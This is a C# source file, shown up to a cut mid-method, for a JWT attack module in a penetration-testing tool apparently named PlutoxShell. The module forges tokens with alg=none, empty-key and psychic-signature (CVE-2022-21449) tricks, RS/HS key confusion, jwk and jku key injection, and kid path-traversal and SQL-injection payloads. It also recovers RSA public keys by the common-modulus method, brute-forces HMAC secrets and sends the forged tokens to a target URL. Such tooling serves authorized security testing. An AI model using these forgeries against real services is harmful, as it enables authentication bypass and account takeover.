using System.Numerics;
using System.Security.Cryptography;
using System.Text;
using System.Text.Json.Nodes;
using System.Text.RegularExpressions;
using PlutoxShell.Builtin.Native.Infrastructure;

namespace PlutoxShell.Builtin.Native.Features.Recon;

/// <summary>
/// JWT 解析、弱密钥检测、已知攻击构造与在线验证（jwt_tool 2.3.0 的原生实现）。
/// 全部使用 .NET 内置密码学库，不调用 Python 或外部命令。
/// </summary>
public sealed class JwtFeature : INativeFeature
{
    // jwt-common.txt + Common JWT secrets 的精简内置字典
    private static readonly string[] CommonSecrets =
    [
        "", "jwt", "jwt-secret", "secret", "secret123", "secretkey", "secret_key", "secret-key",
        "Sup3rS3cr3tk3y", "supersecret", "supersecretkey", "super-secret-password", "S0M3S3CR3TK3Y",
        "s3cr3t", "S3cr3t123", "S3cr3Tk3Y", "S3cr3t_K#Key", "password", "mypass", "my$ecretK3y",
        "my secret", "my key", "mysecretkey", "mysupersecretkey", "key", "key1", "key2", "key3",
        "key4", "kkey", "temp", "tempkey", "temp_key", "temporary", "test", "testing", "testing1",
        "test-key", "example_key", "example-hmac-key", "hmac-secret", "hs256-secret",
        "your-256-bit-secret", "your-384-bit-secret", "your-512-bit-secret", "your-top-secret-key",
        "your-own-jwt-secret", "YOUR_HMAC_KEY", "THE_SAME_HMAC_KEY", "shared_secret", "shared-secret",
        "verysecret", "top secret", "toomanysecrets", "too many secrets", "xxx", "XYZ", "guest",
        "admin", "qwerty", "12345", "123456", "12345678901234567890123456789012",
        "012345678901234567890123456789XY", "hard!to-guess_secret", "Hello, World!", "shhhhh",
        "shhhhhhared-secret", "Setec Astronomy", "SignerTest", "foobar_template", "template",
        "original secret string", "Original secret string", "symmetric key", "temporary_secret",
        "temporary_secret_key", "temporary_passkey", "my_temp_secret_key", "newSecret",
        "custom", "default-key", "client_secret_basic",
    ];

    // 大字典仅在 crack 模式按需加载，普通解析仍使用上方的快速字典。
    private static readonly Lazy<IReadOnlyList<string>> ExpandedSecrets = new(() =>
        CommonSecrets.Concat(NativeResources.ReadText("jwt/passwords.txt")
                .Split(new[] { "\r\n", "\n" }, StringSplitOptions.None)
                .Where(line => line.Length > 0))
            .Distinct(StringComparer.Ordinal)
            .ToArray());

    private static readonly string[] AdminClaims =
        ["role", "roles", "admin", "is_admin", "isadmin", "superuser", "permissions", "scope", "group", "groups"];

    private static readonly byte[] Sha256DigestInfo = Convert.FromHexString("3031300D060960864801650304020105000420");
    private static readonly int[] SmallPrimes = [2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53, 59, 61, 67, 71];

    private static readonly Regex TokenPattern =
        new(@"eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*", RegexOptions.Compiled | RegexOptions.CultureInvariant,
            TimeSpan.FromSeconds(3));

    private sealed record ParsedToken(JsonObject Header, JsonObject Payload, string PayloadB64,
        string SignatureB64, byte[] Signature, string Algorithm, string SigningInput);

    private sealed record Finding(string Category, string Item, string Evidence, string Suggestion, string Status);

    public string Id => "jwt";

    public async Task<NativeScanResult> ExecuteAsync(NativeScanRequest request, NativeExecutionContext context,
        CancellationToken cancellationToken)
    {
        var mode = request.Option("mode", "analyze");
        var raw = request.Option("jwt", "").Trim();
        var token = ExtractToken(raw);
        if (token.Length == 0) throw new InvalidOperationException("请填写 JWT Token");
        var timeout = request.OptionInt("timeout", 8, 1, 60);
        var secretMode = request.Option("secret-mode", "UTF-8").Trim();
        var result = new NativeScanResult();

        context.Progress(5, "解析 JWT");
        var parsed = ParseToken(token);
        result.Records.Add(new NativeScanRecord
        {
            Title = $"Token 解析 · {parsed.Algorithm}",
            Value = $"header: {parsed.Header.ToJsonString()}",
            Status = "info",
            Detail = $"payload: {parsed.Payload.ToJsonString()}",
            Data =
            {
                ["category"] = "Token 解析",
                ["alg"] = parsed.Algorithm,
                ["header"] = parsed.Header.ToJsonString(),
                ["payload"] = parsed.Payload.ToJsonString(),
                ["signature"] = parsed.SignatureB64,
            },
        });

        var findings = Analyze(parsed, secretMode);
        context.Progress(25, "检测已知弱点");
        foreach (var finding in findings) Add(result, finding);

        var headerJson = request.Option("header-json", "").Trim();
        var payloadJson = request.Option("payload-json", "").Trim();
        var signAlg = request.Option("sign-alg", "").Trim();
        var signKey = request.Option("sign-key", "").Trim();
        if (headerJson.Length > 0 || payloadJson.Length > 0 || signAlg.Length > 0)
        {
            context.Progress(35, "自定义 Header / Payload 重签");
            var (custom, error) = BuildCustomToken(parsed, headerJson, payloadJson, signAlg, signKey);
            if (custom is null)
            {
                Add(result, new Finding("自定义重签", "重签失败", error ?? "未知错误",
                    "检查 Header / Payload 是否为合法 JSON，HS 需提供密钥，RS / ES 需提供私钥 PEM。", "warning"));
            }
            else
            {
                Add(result, new Finding("自定义重签", "自定义 Token", custom,
                    $"使用 {(signAlg.Length > 0 ? signAlg : "原算法")} 重新签名", "warning"));
            }
        }

        var fullCheck = request.OptionBool("full-check", false);
        var exploit = fullCheck ? "all" : request.Option("exploit", "all");
        var claim = request.Option("claim", "").Trim();
        var pubKey = request.Option("pubkey", "").Trim();
        var jwksUrl = request.Option("jwks-url", "").Trim();
        var secondToken = ExtractToken(request.Option("jwt2", "").Trim());
        var generated = new List<(string Name, string Token, string Note)>();
        if (mode is "analyze" or "send")
        {
            context.Progress(40, fullCheck ? "一键全检测：构造全部攻击 Token" : "构造攻击 Token");
            generated = BuildExploits(parsed, exploit, claim, pubKey, jwksUrl, secondToken, result, context, cancellationToken);
            foreach (var (name, value, note) in generated)
            {
                result.Records.Add(new NativeScanRecord
                {
                    Title = $"攻击 Token · {name}",
                    Value = value,
                    Status = "warning",
                    Detail = note,
                    Data = { ["category"] = "攻击载荷", ["item"] = name, ["token"] = value },
                });
            }
        }

        if (mode == "crack")
        {
            context.Progress(55, "HMAC 弱密钥爆破");
            var wordlist = request.Option("wordlist", "").Trim();
            var secret = request.Option("secret", "").Trim();
            var key = Crack(parsed, secret, wordlist, secretMode, context, cancellationToken);
            Add(result, key is null
                ? new Finding("弱密钥", "HMAC 密钥", "内置字典与自定义字典均未命中", "使用长度足够的随机密钥，避免可猜测口令。", "info")
                : new Finding("弱密钥", "HMAC 密钥", key, "立即更换密钥并轮换已签发 Token。", "success"));
        }

        if (mode == "verify")
        {
            context.Progress(60, "验证签名");
            var keyFile = request.Option("pubkey", "").Trim();
            var jwksFile = request.Option("jwks", "").Trim();
            var verdict = Verify(parsed, keyFile, jwksFile);
            Add(result, new Finding("签名验证", parsed.Algorithm, verdict.Message, verdict.Message, verdict.Valid ? "success" : "info"));
        }

        if (mode == "send")
        {
            var url = request.Option("url", "").Trim();
            if (!request.OptionBool("confirm", false))
            {
                Add(result, new Finding("在线验证", "发送测试 Token", "未勾选授权确认，已跳过",
                    "确认已获授权后勾选“确认发送测试 Token”。", "info"));
                context.Log("未确认授权，跳过在线发送", "warning");
            }
            else if (url.Length == 0)
            {
                Add(result, new Finding("在线验证", "发送测试 Token", "未填写目标 URL", "填写接收 Token 的接口地址。", "warning"));
            }
            else
            {
                context.Progress(70, "发送测试 Token");
                var sent = await SendAllAsync(url, token, generated, request, timeout, result, cancellationToken)
                    .ConfigureAwait(false);
                context.Log($"已发送 {sent} 个 Token", "info");
            }
        }

        result.Summary = $"{parsed.Algorithm} · 发现 {result.Records.Count(record => record.Status == "success")} 个确认问题、" +
            $"{result.Records.Count(record => record.Status == "warning")} 个待复核项、构造 {generated.Count} 个攻击 Token";
        context.Progress(96, "导出结果");
        var csv = await NativeOutput.WriteCsvAsync(request, context, "jwt",
            ["序号", "类别", "项目", "状态", "证据", "建议"],
            result.Records.Select((record, index) => (IEnumerable<object?>)
            [
                index + 1,
                record.Data.TryGetValue("category", out var category) ? category : "",
                record.Title,
                record.Status,
                record.Data.TryGetValue("token", out var tokenValue) ? tokenValue
                    : record.Data.TryGetValue("header", out var header) ? header : record.Detail,
                record.Data.TryGetValue("suggestion", out var suggestion) ? suggestion : "",
            ]),
            cancellationToken).ConfigureAwait(false);
        if (csv.Length > 0) result.Files.Add(csv);
        if (request.OptionBool("burp-export", false))
        {
            var intruder = await NativeOutput.WriteTextAsync(request, context, "jwt-intruder", ".txt",
                generated.Select(item => item.Token), cancellationToken).ConfigureAwait(false);
            if (intruder.Length > 0) result.Files.Add(intruder);
        }

        context.Progress(100, "完成");
        return result;
    }

    private static void Add(NativeScanResult result, Finding finding) =>
        result.Records.Add(new NativeScanRecord
        {
            Title = finding.Item,
            Value = finding.Evidence,
            Status = finding.Status,
            Detail = finding.Suggestion,
            Data =
            {
                ["category"] = finding.Category,
                ["suggestion"] = finding.Suggestion,
                ["evidence"] = finding.Evidence,
            },
        });

    private static string ExtractToken(string raw)
    {
        var match = TokenPattern.Match(raw);
        return match.Success ? match.Value : raw;
    }

    private static ParsedToken ParseToken(string token)
    {
        if (token.StartsWith("Bearer ", StringComparison.OrdinalIgnoreCase)) token = token[7..].Trim();
        var parts = token.Split('.');
        if (parts.Length == 5) throw new InvalidOperationException("检测到 JWE（5 段），当前仅支持 JWS 三段式 Token");
        if (parts.Length != 3) throw new InvalidOperationException("JWT 格式错误：应为 header.payload.signature 三段");

        JsonObject header;
        JsonObject payload;
        try
        {
            header = JsonNode.Parse(Encoding.UTF8.GetString(Base64UrlDecode(parts[0]))) as JsonObject
                ?? throw new InvalidOperationException();
            payload = JsonNode.Parse(Encoding.UTF8.GetString(Base64UrlDecode(parts[1]))) as JsonObject
                ?? throw new InvalidOperationException();
        }
        catch (InvalidOperationException)
        {
            throw new InvalidOperationException("JWT 解析失败：Header 或 Payload 不是合法 JSON");
        }
        catch (Exception)
        {
            throw new InvalidOperationException("JWT 解析失败：Base64Url 解码失败");
        }

        var algorithm = Text(header["alg"]);
        var signature = parts[2].Length == 0 ? [] : Base64UrlDecode(parts[2]);
        return new ParsedToken(header, payload, parts[1], parts[2], signature, algorithm,
            parts[0] + "." + parts[1]);
    }

    private static List<Finding> Analyze(ParsedToken token, string secretMode)
    {
        var findings = new List<Finding>();
        var algorithm = token.Algorithm.ToUpperInvariant();
        var payload = token.Payload;

        if (algorithm.Length == 0) findings.Add(new("配置风险", "alg 缺失", "Header 中没有 alg 字段", "显式校验 alg 白名单。", "warning"));
        if (algorithm == "NONE")
            findings.Add(new("严重问题", "alg=none", "Token 未签名且声明 alg=none", "服务端必须拒绝 alg=none 的 Token。", "success"));
        if (token.SignatureB64.Length == 0 && algorithm != "NONE")
            findings.Add(new("严重问题", "空签名", "Token 签名为空，需确认服务端是否校验签名", "强制校验签名，拒绝空签名。", "success"));

        var kid = Text(token.Header["kid"]);
        if (kid.Contains("..", StringComparison.Ordinal) || kid.Contains('/', StringComparison.Ordinal) ||
            kid.Contains("\\", StringComparison.Ordinal) || kid.Contains("'", StringComparison.Ordinal))
            findings.Add(new("严重问题", "kid 注入特征", kid, "禁止将 kid 直接拼接到文件路径或 SQL 语句。", "success"));
        if (token.Header["jku"] is not null || token.Header["x5u"] is not null)
            findings.Add(new("配置风险", "外部密钥地址", Text(token.Header["jku"] ?? token.Header["x5u"]),
                "将 jku/x5u 限制为可信域名白名单。", "warning"));
        if (token.Header["jwk"] is not null)
            findings.Add(new("配置风险", "内联 JWK", "Header 自带公钥", "禁止信任 Header 内嵌的 jwk。", "warning"));

        var now = DateTimeOffset.UtcNow.ToUnixTimeSeconds();
        var exp = Number(payload["exp"]);
        var nbf = Number(payload["nbf"]);
        var iat = Number(payload["iat"]);
        if (exp is not null && exp < now)
            findings.Add(new("Token 状态", "已过期", $"exp={exp}", "这是正常状态；如仍可访问说明服务端未校验 exp。", "warning"));
        if (nbf is not null && nbf > now)
            findings.Add(new("Token 状态", "尚未生效", $"nbf={nbf}", "检查服务端是否校验 nbf。", "info"));
        if (exp is not null && iat is not null && exp - iat > 30 * 24 * 3600)
            findings.Add(new("配置风险", "有效期过长", $"iat={iat} exp={exp}", "缩短 Token 有效期并配合刷新机制。", "warning"));
        if (exp is null)
            findings.Add(new("配置风险", "缺少 exp", "Payload 未设置过期时间", "为 Token 设置合理的 exp。", "warning"));

        foreach (var claim in AdminClaims)
        {
            if (payload[claim] is null) continue;
            findings.Add(new("权限声明", "敏感声明", $"{claim}={payload[claim]?.ToJsonString()}",
                "确认权限声明由服务端签发，不能由客户端修改。", "info"));
        }

        if (algorithm.StartsWith("HS", StringComparison.Ordinal) && token.Signature.Length > 0)
        {
            var secret = FindWeakSecret(token, secretMode);
            if (secret is not null)
                findings.Add(new("严重问题", "弱 HMAC 密钥", secret, "立即更换为高强度随机密钥。", "success"));
        }

        if (algorithm.StartsWith("RS", StringComparison.Ordinal) || algorithm.StartsWith("ES", StringComparison.Ordinal))
        {
            if (token.Signature.Length == 32 || token.Signature.Length == 48 || token.Signature.Length == 64)
                findings.Add(new("配置风险", "签名长度异常", $"{algorithm} 签名仅 {token.Signature.Length} 字节", "可能实际使用 HMAC，检查是否可 RS/HS 混淆。", "warning"));
        }

        return findings;
    }

    private static string? FindWeakSecret(ParsedToken token, string secretMode)
    {
        if (!TryHashName(token.Algorithm, out _)) return null;
        foreach (var secret in CommonSecrets)
        {
            if (TryMatchSecret(token, secret, secretMode, out var matchedMode))
                return FormatSecret(secret, matchedMode);
        }
        return null;
    }

    private static bool TryMatchSecret(ParsedToken token, string secret, string mode, out string matchedMode)
    {
        foreach (var candidateMode in SecretModes(mode))
        {
            if (!TryEncodeSecret(secret, candidateMode, out var key)) continue;
            var candidate = Sign(token.Algorithm, token.SigningInput, key);
            if (!candidate.SequenceEqual(token.Signature)) continue;
            matchedMode = candidateMode;
            return true;
        }
        matchedMode = "";
        return false;
    }

    private static string[] SecretModes(string mode) => mode.Trim().ToUpperInvariant() switch
    {
        "" or "UTF-8" or "UTF8" or "RAW" => ["UTF-8"],
        "BASE64" => ["Base64"],
        "HEX" => ["Hex"],
        "MD5" => ["MD5"],
        "16MD5" or "16-MD5" or "MD5-16" => ["16MD5"],
        "ALL" => ["UTF-8", "Base64", "Hex", "MD5", "16MD5"],
        _ => throw new InvalidOperationException($"未知的密钥编码模式：{mode}"),
    };

    private static bool TryEncodeSecret(string secret, string mode, out byte[] key)
    {
        try
        {
            switch (mode)
            {
                case "UTF-8":
                    key = Encoding.UTF8.GetBytes(secret);
                    return true;
                case "Base64":
                    var base64 = string.Concat(secret.Where(character => !char.IsWhiteSpace(character)))
                        .Replace('-', '+').Replace('_', '/');
                    base64 += (base64.Length % 4) switch
                    {
                        0 => "",
                        2 => "==",
                        3 => "=",
                        _ => throw new FormatException("Base64 长度无效"),
                    };
                    key = Convert.FromBase64String(base64);
                    return true;
                case "Hex":
                    key = Convert.FromHexString(string.Concat(secret.Where(character => !char.IsWhiteSpace(character))));
                    return true;
                case "MD5":
                case "16MD5":
                    var digest = Convert.ToHexString(MD5.HashData(Encoding.UTF8.GetBytes(secret))).ToLowerInvariant();
                    key = Encoding.ASCII.GetBytes(mode == "MD5" ? digest : digest[8..24]);
                    return true;
                default:
                    throw new InvalidOperationException($"未知的密钥编码模式：{mode}");
            }
        }
        catch (FormatException)
        {
            key = [];
            return false;
        }
    }

    private static string FormatSecret(string secret, string mode) =>
        mode == "UTF-8" ? secret : $"{secret} [{mode}]";

    private static List<(string Name, string Token, string Note)> BuildExploits(ParsedToken token, string exploit,
        string claim, string pubKey, string jwksUrl, string secondToken, NativeScanResult result,
        NativeExecutionContext context, CancellationToken cancellationToken)
    {
        var items = new List<(string, string, string)>();
        var selected = exploit == "all" ? "anbkispc" : exploit;
        var payload = (JsonObject)token.Payload.DeepClone();
        var inject = ParseClaim(claim);
        if (inject is not null) payload[inject.Value.Key] = inject.Value.Value;
        var signedPayload = FreshenExp(payload, out var expNote);
        string Note(string text) => expNote is null ? text : $"{text}；{expNote}";

        if (selected.Contains('a'))
        {
            foreach (var alg in new[] { "none", "None", "NoNe", "NONE" })
            {
                var header = (JsonObject)token.Header.DeepClone();
                header["alg"] = alg;
                foreach (var field in new[] { "jwk", "jku", "x5u", "kid" }) header.Remove(field);
                items.Add(($"alg={alg}", EncodeJson(header) + "." + EncodeJson(payload) + ".",
                    "经典 alg=none 绕过，目标必须拒绝无签名 Token"));
            }
        }

        if (selected.Contains('n'))
        {
            var header = (JsonObject)token.Header.DeepClone();
            items.Add(("null 签名", EncodeJson(header) + "." + EncodeJson(payload) + ".",
                "保留原 alg 但签名置空，测试服务端是否校验签名"));
        }

        if (selected.Contains('b'))
        {
            var header = (JsonObject)token.Header.DeepClone();
            header["alg"] = "HS256";
            var input = EncodeJson(header) + "." + EncodeJson(signedPayload);
            items.Add(("空密钥", input + "." + Base64UrlEncode(Sign("HS256", input, [])),
                Note("使用空字符串作为 HMAC 密钥签名")));
        }

        if (selected.Contains('p'))
        {
            var header = (JsonObject)token.Header.DeepClone();
            header["alg"] = "ES256";
            items.Add(("Psychic 签名", EncodeJson(header) + "." + EncodeJson(signedPayload) + ".MAYCAQACAQA",
                Note("CVE-2022-21449：ECDSA r=0,s=0 空签名")));
        }

        if (selected.Contains('k') && pubKey.Length > 0)
        {
            var material = ReadKeyMaterial(pubKey);
            if (material.Length > 0)
            {
                var header = (JsonObject)token.Header.DeepClone();
                header["alg"] = "HS256";
                var input = EncodeJson(header) + "." + EncodeJson(signedPayload);
                items.Add(("RS/HS 密钥混淆", input + "." + Base64UrlEncode(Sign("HS256", input, Encoding.UTF8.GetBytes(material))),
                    Note("使用公钥 PEM 文本作为 HMAC 密钥签名")));
            }
        }
        else if (selected.Contains('k'))
        {
            context.Log("未提供公钥 PEM，跳过 RS/HS 密钥混淆", "warning");
        }

        if (selected.Contains('i'))
        {
            var header = (JsonObject)token.Header.DeepClone();
            var (value, jwks) = BuildJwksToken(header, signedPayload, null);
            items.Add(("内联 JWKS 注入", value, Note("Header 内嵌 RSA 公钥并自行签名")));
            result.Records.Add(new NativeScanRecord
            {
                Title = "JWKS 公钥",
                Value = jwks,
                Status = "info",
                Detail = Note("内联 JWKS 使用的公钥集"),
                Data = { ["category"] = "攻击载荷", ["jwks"] = jwks },
            });
        }

        if (selected.Contains('s'))
        {
            if (jwksUrl.Length == 0)
            {
                context.Log("未填写 JWKS 托管地址，跳过 jku 远端密钥注入", "warning");
            }
            else
            {
                var header = (JsonObject)token.Header.DeepClone();
                var (value, jwks) = BuildJwksToken(header, signedPayload, jwksUrl);
                items.Add(("jku 远端密钥注入", value, Note($"需将 JWKS 部署到 {jwksUrl} 后再发送")));
                result.Records.Add(new NativeScanRecord
                {
                    Title = "待托管 JWKS",
                    Value = jwksUrl,
                    Status = "info",
                    Detail = jwks,
                    Data = { ["category"] = "攻击载荷", ["jwks"] = jwks },
                });
                var (bash, python) = BuildHostingCommands(jwksUrl, jwks);
                result.Records.Add(new NativeScanRecord
                {
                    Title = "jku 托管命令",
                    Value = python,
                    Status = "info",
                    Detail = $"Bash：{bash}\n在可控主机的 Web 根目录执行，并按实际 URL 调整端口和路径。",
                    Data = { ["category"] = "攻击载荷", ["bash"] = bash, ["python"] = python },
                });
            }
        }

        if (selected.Contains('i'))
        {
            var kidPayloads = new[]
            {
                "../../../../../../dev/null",
                "..%2f..%2f..%2f..%2f..%2fdev%2fnull",
                "' UNION SELECT '1' --",
            };
            foreach (var kid in kidPayloads)
            {
                var header = (JsonObject)token.Header.DeepClone();
                header["alg"] = "HS256";
                header["kid"] = kid;
                var input = EncodeJson(header) + "." + EncodeJson(signedPayload);
                items.Add(($"kid 注入 · {kid}", input + "." + Base64UrlEncode(Sign("HS256", input, [])),
                    Note("测试 kid 路径穿越或 SQL 注入，签名使用空密钥")));
            }
        }

        if (selected.Contains('c'))
        {
            if (secondToken.Length == 0)
            {
                context.Log("未提供第二个 RS256 Token，跳过共模攻击", "warning");
            }
            else
            {
                context.Progress(45, "共模攻击：恢复并验证 RSA 公钥");
                try
                {
                    var recovered = RecoverPublicKeys(token, ParseToken(secondToken), cancellationToken);
                    if (recovered.Count == 0)
                        Add(result, new Finding("共模攻击", "RSA 公钥恢复", "未得到有效候选",
                            "确认两个 Token 使用同一 RSA 私钥、RS256 与 PKCS#1 v1.5 签名。", "info"));
                    foreach (var key in recovered)
                    {
                        Add(result, new Finding("共模攻击", $"共模恢复 RSA 公钥 · e={key.Exponent}", key.Pem,
                            $"已用原签名验证，{key.Bits} bit；下列混淆 Token 直接使用该公钥作为 HMAC 密钥。", "success"));
                        var header = (JsonObject)token.Header.DeepClone();
                        header["alg"] = "HS256";
                        foreach (var field in new[] { "jwk", "jku", "x5u" }) header.Remove(field);
                        var input = EncodeJson(header) + "." + EncodeJson(signedPayload);
                        items.Add(("共模恢复 + RS/HS 混淆",
                            input + "." + Base64UrlEncode(Sign("HS256", input, Encoding.UTF8.GetBytes(key.Pem))),
                            Note($"使用共模恢复的 RSA 公钥（e={key.Exponent}）作为 HMAC 密钥")));
                    }
                }
                catch (Exception exception) when (exception is InvalidOperationException or FormatException or CryptographicException)
                {
                    Add(result, new Finding("共模攻击", "RSA 公钥恢复", exception.Message,
                        "输入两个同一私钥签发的 RS256 Token；e=65537 的大数计算可能需要等待。", "warning"));
                }
            }
        }

        return items;
    }

    private static JsonObject FreshenExp(JsonObject source, out string? note)
    {
        var payload = (JsonObject)source.DeepClone();
        var exp = Number(payload["exp"]);
        var now = DateTimeOffset.UtcNow.ToUnixTimeSeconds();
        note = null;
        if (exp is null || exp >= now + 600) return payload;
        var newExp = now + 3600;
        payload["exp"] = newExp;
        var state = exp < now ? "已过期" : "即将过期";
        note = $"原 exp={exp} {state}，自动续期为 {newExp}";
        return payload;
    }

    private static (string Bash, string Python) BuildHostingCommands(string jwksUrl, string jwks)
    {
        var fileName = "jwks.json";
        if (Uri.TryCreate(jwksUrl, UriKind.Absolute, out var uri))
        {
            var candidate = Uri.UnescapeDataString(uri.Segments.LastOrDefault() ?? "");
            var safe = new string(candidate.Where(character =>
                char.IsAsciiLetterOrDigit(character) || character is '.' or '_' or '-').ToArray());
            if (safe.Length is > 0 and <= 128) fileName = safe;
        }
        var encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes(jwks));
        var bash = $"printf '%s' '{encoded}' | base64 -d > {fileName} && python3 -m http.server 8000";
        var python = $"python3 -c \"import base64,pathlib;pathlib.Path('{fileName}').write_bytes(base64.b64decode('{encoded}'))\" && python3 -m http.server 8000";
        return (bash, python);
    }

    private static List<(string Pem, int Exponent, int Bits)> RecoverPublicKeys(ParsedToken first,
        ParsedToken second, CancellationToken cancellationToken)
    {
        if (!first.Algorithm.Equals("RS256", StringComparison.OrdinalIgnoreCase) ||
            !second.Algorithm.Equals("RS256", StringComparison.OrdinalIgnoreCase))
            throw new InvalidOperationException("共模攻击仅支持两个 RS256 Token");
        if (first.SigningInput.Equals(second.SigningInput, StringComparison.Ordinal))
            throw new InvalidOperationException("两个 Token 的 Header/Payload 必须不同");
        if (first.Signature.Length == 0 || first.Signature.Length != second.Signature.Length)
            throw new InvalidOperationException("两个 Token 的 RSA 签名长度必须一致");

        var message1 = Encoding.ASCII.GetBytes(first.SigningInput);
        var message2 = Encoding.ASCII.GetBytes(second.SigningInput);
        var signature1 = new BigInteger(first.Signature, isUnsigned: true, isBigEndian: true);
        var signature2 = new BigInteger(second.Signature, isUnsigned: true, isBigEndian: true);
        var encoded1 = new BigInteger(EmsaPkcs1V15Sha256(message1, first.Signature.Length),
            isUnsigned: true, isBigEndian: true);
        var encoded2 = new BigInteger(EmsaPkcs1V15Sha256(message2, second.Signature.Length),
            isUnsigned: true, isBigEndian: true);
        var recovered = new List<(string Pem, int Exponent, int Bits)>();

        foreach (var exponent in new[] { 3, 5, 17, 65537 })
        {
            cancellationToken.ThrowIfCancellationRequested();
            var difference1 = BigInteger.Pow(signature1, exponent) - encoded1;
            var difference2 = BigInteger.Pow(signature2, exponent) - encoded2;
            var modulus = BigInteger.GreatestCommonDivisor(difference1, difference2);
            if (modulus <= BigInteger.One) continue;

            // GCD 可能是真实模数的小倍数；每个候选都必须通过原签名校验。
            for (var attempt = 0; attempt < 64 && modulus > BigInteger.One; attempt++)
            {
                try
                {
                    using var rsa = RSA.Create();
                    rsa.ImportParameters(new RSAParameters
                    {
                        Modulus = modulus.ToByteArray(isUnsigned: true, isBigEndian: true),
                        Exponent = new BigInteger(exponent).ToByteArray(isUnsigned: true, isBigEndian: true),
                    });
                    if (rsa.VerifyData(message1, first.Signature, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1))
                    {
                        recovered.Add((rsa.ExportSubjectPublicKeyInfoPem(), exponent, rsa.KeySize));
                        break;
                    }
                }
                catch (CryptographicException)
                {
                    // 候选模数不合法或签名长度不匹配时继续去除小因子。
                }

                var factor = SmallPrimes.FirstOrDefault(prime => modulus % prime == BigInteger.Zero);
                if (factor == 0) break;
                modulus /= factor;
            }

            // 一个 RSA 公钥只有一个公开指数，验证成功后无需尝试更大指数。
            if (recovered.Count > 0) break;
        }
        return recovered;
    }

    private static byte[] EmsaPkcs1V15Sha256(byte[] message, int modulusSize)
    {
        var digest = SHA256.HashData(message);
        var paddingLength = modulusSize - Sha256DigestInfo.Length - digest.Length - 3;
        if (paddingLength < 8) throw new InvalidOperationException("RSA 模数长度不足以编码 SHA-256 签名");
        var encoded = new byte[modulusSize];
        encoded[1] = 1;
        encoded.AsSpan(2, paddingLength).Fill(0xFF);
        var offset = 2 + paddingLength;
        encoded[offset] = 0;
        Sha256DigestInfo.CopyTo(encoded, offset + 1);
        digest.CopyTo(encoded, offset + 1 + Sha256DigestInfo.Length);
        return encoded;
    }

    private static (string Token, string Jwks) BuildJwksToken(JsonObject header, JsonObject payload, string? jwksUrl)
    {
        using var rsa = RSA.Create(2048);
        var parameters = rsa.ExportParameters(false);
        var jwk = new JsonObject
        {
            ["kty"] = "RSA",
            ["kid"] = "plutox",
            ["use"] = "sig",
            ["alg"] = "RS256",
            ["n"] = Base64UrlEncode(parameters.Modulus!),
            ["e"] = Base64UrlEncode(parameters.Exponent!),
        };
        var jwks = new JsonObject { ["keys"] = new JsonArray(jwk.DeepClone()) }.ToJsonString();
        header["alg"] = "RS256";
        header["kid"] = "plutox";
        foreach (var field in new[] { "jwk", "jku", "x5u", "x5c" }) header.Remove(field);
        if (jwksUrl is null) header["jwk"] = jwk;
        else header["jku"] = jwksUrl;
        var input = EncodeJson(header) + "." + EncodeJson(payload);
        var signature = rsa.SignData(Encoding.ASCII.GetBytes(input), HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1);
        return (input + "." + Base64UrlEncode(signature), jwks);
    }

    private static (string? Token, string? Error) BuildCustomToken(ParsedToken token, string headerJson,
        string payloadJson, string algorithm, string key)
    {
        JsonObject header;
        JsonObject payload;
        try
        {
            header = headerJson.Length == 0
                ? (JsonObject)token.Header.DeepClone()
                : JsonNode.Parse(headerJson) as JsonObject ?? throw new InvalidOperationException();
            payload = payloadJson.Length == 0
                ? (JsonObject)token.Payload.DeepClone()
                : JsonNode.Parse(payloadJson) as JsonObject ?? throw new InvalidOperationException();
        }
        catch
        {
            return (null, "自定义 Header / Payload 必须是合法的 JSON 对象");
        }

        var alg = algorithm.Length > 0 ? algorithm : Text(header["alg"]);
        if (alg.Length == 0) alg = "HS256";
        header["alg"] = alg;

        var input = EncodeJson(header) + "." + EncodeJson(payload);
        try
        {
            var signature = SignCustom(alg, input, key);
            return (input + "." + (signature.Length == 0 ? "" : Base64UrlEncode(signature)), null);
        }
        catch (Exception exception)
        {
            return (null, exception.Message);
        }
    }

    private static byte[] SignCustom(string algorithm, string signingInput, string key)
    {
        var alg = algorithm.ToUpperInvariant();
        if (alg == "NONE") return [];
        if (!TryHashName(alg, out var hash)) throw new InvalidOperationException($"不支持的签名算法：{algorithm}");
        var data = Encoding.ASCII.GetBytes(signingInput);

        if (alg.StartsWith("HS", StringComparison.Ordinal))
        {
            if (key.Length == 0) throw new InvalidOperationException("HS 签名需要在“签名密钥”中填写密钥");
            return Sign(alg, signingInput, Encoding.UTF8.GetBytes(key));
        }

        var material = ReadKeyMaterial(key);
        if (material.Length == 0) throw new InvalidOperationException("RS / ES 签名需要在“签名密钥”中填写私钥 PEM 路径或内容");
        if (alg.StartsWith("RS", StringComparison.Ordinal) || alg.StartsWith("PS", StringComparison.Ordinal))
        {
            using var rsa = RSA.Create();
            rsa.ImportFromPem(material);
            var padding = alg.StartsWith("PS", StringComparison.Ordinal)
                ? RSASignaturePadding.Pss
                : RSASignaturePadding.Pkcs1;
            return rsa.SignData(data, hash, padding);
        }

        if (alg.StartsWith("ES", StringComparison.Ordinal))
        {
            using var ecdsa = ECDsa.Create();
            ecdsa.ImportFromPem(material);
            return ecdsa.SignData(data, hash);
        }

        throw new InvalidOperationException($"不支持的签名算法：{algorithm}");
    }

    private static string? Crack(ParsedToken token, string secret, string wordlist, string secretMode,
        NativeExecutionContext context, CancellationToken cancellationToken)
    {
        if (!token.Algorithm.ToUpperInvariant().StartsWith("HS", StringComparison.Ordinal) || token.Signature.Length == 0)
            throw new InvalidOperationException("仅支持对 HMAC（HS256/384/512）Token 爆破密钥");

        if (secret.Length > 0)
            return TryMatchSecret(token, secret, secretMode, out var matchedMode)
                ? FormatSecret(secret, matchedMode)
                : null;

        var tested = 0;
        foreach (var item in ExpandedSecrets.Value)
        {
            cancellationToken.ThrowIfCancellationRequested();
            if (TryMatchSecret(token, item, secretMode, out var matchedMode)) return FormatSecret(item, matchedMode);
            if (++tested % 50000 == 0) context.Log($"已测试 {tested} 个内置密钥", "info");
        }

        if (wordlist.Length == 0) return null;
        var path = ResolvePath(wordlist);
        if (!File.Exists(path))
        {
            context.Log($"字典不存在：{path}", "warning");
            return null;
        }

        foreach (var line in File.ReadLines(path))
        {
            cancellationToken.ThrowIfCancellationRequested();
